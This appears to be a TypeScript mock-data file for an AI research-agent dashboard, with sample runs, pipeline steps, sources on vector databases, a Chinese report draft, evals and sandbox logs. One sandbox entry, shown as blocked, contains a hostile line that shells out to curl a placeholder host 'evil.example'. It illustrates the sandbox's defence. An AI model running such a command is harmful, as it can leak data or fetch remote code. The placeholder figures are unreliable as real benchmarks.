export type RunStatus = "queued" | "planning" | "running" | "waiting_approval" | "completed" | "failed" | "cancelled";

export interface Run {
  id: string;
  topic: string;
  status: RunStatus;
  steps: number;
  maxSteps: number;
  tokens: number;
  maxTokens: number;
  costCents: number;
  maxCostCents: number;
  updatedAt: string;
  sandbox: boolean;
}

export interface Step {
  seq: number;
  node: string;
  status: "ok" | "running" | "waiting" | "failed";
  ms: number;
  tokens: number;
  costCents: number;
  summary: string;
  input?: string;
  output?: string;
}

export interface Source {
  id: number;
  title: string;
  url: string;
  domain: string;
  quote: string;
  verdict: "support" | "refute" | "neutral";
  relevance: number;
  conflict?: boolean;
}

export interface SandboxRun {
  id: number;
  status: "ok" | "blocked" | "timeout" | "error" | "pending";
  reason?: string;
  code: string;
  stdout?: string;
  ms: number;
  at: string;
}

export const runs: Run[] = [
  {
    id: "r-2f91", topic: "2026 年向量数据库选型：Qdrant、Milvus、pgvector 的成本与召回对比",
    status: "running", steps: 11, maxSteps: 24, tokens: 86400, maxTokens: 200000, costCents: 182, maxCostCents: 500,
    updatedAt: "2 分钟前", sandbox: true,
  },
  {
    id: "r-2f8c", topic: "FastAPI 与 Django 在 AI 应用后端的工程取舍",
    status: "completed", steps: 18, maxSteps: 24, tokens: 142000, maxTokens: 200000, costCents: 341, maxCostCents: 500,
    updatedAt: "今天 14:20", sandbox: false,
  },
  {
    id: "r-2f77", topic: "LangGraph 断点恢复在生产环境的可靠性",
    status: "waiting_approval", steps: 9, maxSteps: 24, tokens: 61000, maxTokens: 200000, costCents: 120, maxCostCents: 500,
    updatedAt: "今天 11:05", sandbox: true,
  },
  {
    id: "r-2f60", topic: "RAG 混合检索中 RRF 与加权求和的实测差异",
    status: "failed", steps: 6, maxSteps: 24, tokens: 32000, maxTokens: 200000, costCents: 77, maxCostCents: 500,
    updatedAt: "昨天 19:40", sandbox: false,
  },
];

export const steps: Step[] = [
  { seq: 1, node: "planner", status: "ok", ms: 1820, tokens: 1240, costCents: 3, summary: "拆出 4 个子问题", input: "topic: 2026 向量库选型", output: '{"questions":["Qdrant 与 Milvus 的成本差异","pgvector 在千万级的表现","混合检索的召回对比","运维复杂度"]}' },
  { seq: 2, node: "search", status: "ok", ms: 640, tokens: 0, costCents: 0, summary: "SerpAPI → 24 条结果", output: '{"hits":24,"providers":["searxng"]}' },
  { seq: 3, node: "fetch", status: "ok", ms: 4310, tokens: 0, costCents: 0, summary: "抓取 18 篇正文，去重后 14 篇", output: '{"fetched":18,"unique":14}' },
  { seq: 4, node: "evidence_judge", status: "ok", ms: 2210, tokens: 9800, costCents: 21, summary: "保留 37 条证据，标记 3 处冲突" },
  { seq: 5, node: "analyst", status: "ok", ms: 3120, tokens: 14200, costCents: 34, summary: "归纳 9 条要点，绑定证据" },
  { seq: 6, node: "writer", status: "ok", ms: 5210, tokens: 22100, costCents: 52, summary: "生成报告草稿，引用 23 处" },
  { seq: 7, node: "verifier", status: "running", ms: 0, tokens: 0, costCents: 0, summary: "校验引用 23 处，预计 30s" },
];

export const sources: Source[] = [
  { id: 1, title: "Qdrant vs Milvus: cost and performance", url: "https://example.com/qdrant-vs-milvus", domain: "example.com", quote: "Qdrant 在 1 亿向量规模下的内存占用约为 Milvus 的 60%，但缺少分布式写入。", verdict: "support", relevance: 0.92 },
  { id: 2, title: "pgvector 0.8 benchmark", url: "https://example.org/pgvector-bench", domain: "example.org", quote: "pgvector 在 1000 万向量的 HNSW 索引下，召回率 0.95 时 QPS 约为 320。", verdict: "support", relevance: 0.88 },
  { id: 3, title: "Vector DB pricing comparison 2026", url: "https://example.net/pricing", domain: "example.net", quote: "Milvus 自托管成本主要在内存与运维人力，托管版按 CU 计费。", verdict: "neutral", relevance: 0.61 },
  { id: 4, title: "Milvus architecture deep dive", url: "https://example.com/milvus-arch", domain: "example.com", quote: "Milvus 的写入路径依赖 etcd 与对象存储，部署复杂度显著高于单机方案。", verdict: "support", relevance: 0.84 },
  { id: 5, title: "Qdrant single-node limits", url: "https://example.org/qdrant-limits", domain: "example.org", quote: "单机 Qdrant 在 2 亿向量以上会出现明显的查询延迟抖动。", verdict: "refute", relevance: 0.79, conflict: true },
];

export const reportMarkdown = `## 结论

在 **3000 万向量以内、单团队运维** 的场景下，Qdrant 的综合成本最低 [1]；当规模超过 1 亿且需要多租户隔离时，Milvus 的分布式能力更合适 [4]。

### 成本

- 自托管 Qdrant 的内存占用约为 Milvus 的 60% [1]
- pgvector 在 1000 万规模下 QPS ≈ 320（召回 0.95）[2]
- Milvus 托管版按 CU 计费，自托管成本主要是人力 [3]

### 风险

- 单机 Qdrant 在 2 亿向量以上有延迟抖动 [5]，与 [1] 的结论存在冲突，需要结合规模判断。`;

export const sandboxRuns: SandboxRun[] = [
  {
    id: 1, status: "ok", ms: 820, at: "14:22",
    code: "import statistics\nlat = [12, 15, 11, 18, 14]\nprint(statistics.mean(lat))",
    stdout: "14.0",
  },
  {
    id: 2, status: "blocked", reason: "禁止导入 os", ms: 0, at: "14:25",
    code: "import os\nos.system('curl http://evil.example')",
  },
  {
    id: 3, status: "pending", ms: 0, at: "14:31",
    code: "import pandas as pd\ndf = pd.read_csv('/tmp/data.csv')\nprint(df.describe())",
  },
];

export const evals = [
  { id: "E01", topic: "向量库成本对比", type: "对比", passed: true, citation: 0.94, cost: 0.42 },
  { id: "E02", topic: "LangGraph 断点恢复", type: "事实", passed: true, citation: 0.91, cost: 0.28 },
  { id: "E03", topic: "RAG 混合检索实测", type: "对比", passed: false, citation: 0.72, cost: 0.51 },
  { id: "E04", topic: "2026 AI 应用趋势", type: "开放", passed: true, citation: 0.88, cost: 0.63 },
  { id: "E05", topic: "FastAPI vs Django", type: "对比", passed: true, citation: 0.9, cost: 0.37 },
];

export const statusText: Record<string, string> = {
  queued: "排队中", planning: "规划中", running: "运行中", waiting_approval: "待确认",
  completed: "已完成", failed: "失败", cancelled: "已取消",
};

export function statusTone(status: string): string {
  if (status === "completed") return "ok";
  if (status === "failed") return "bad";
  if (status === "waiting_approval") return "warn";
  if (status === "running" || status === "planning") return "run live";
  return "";
}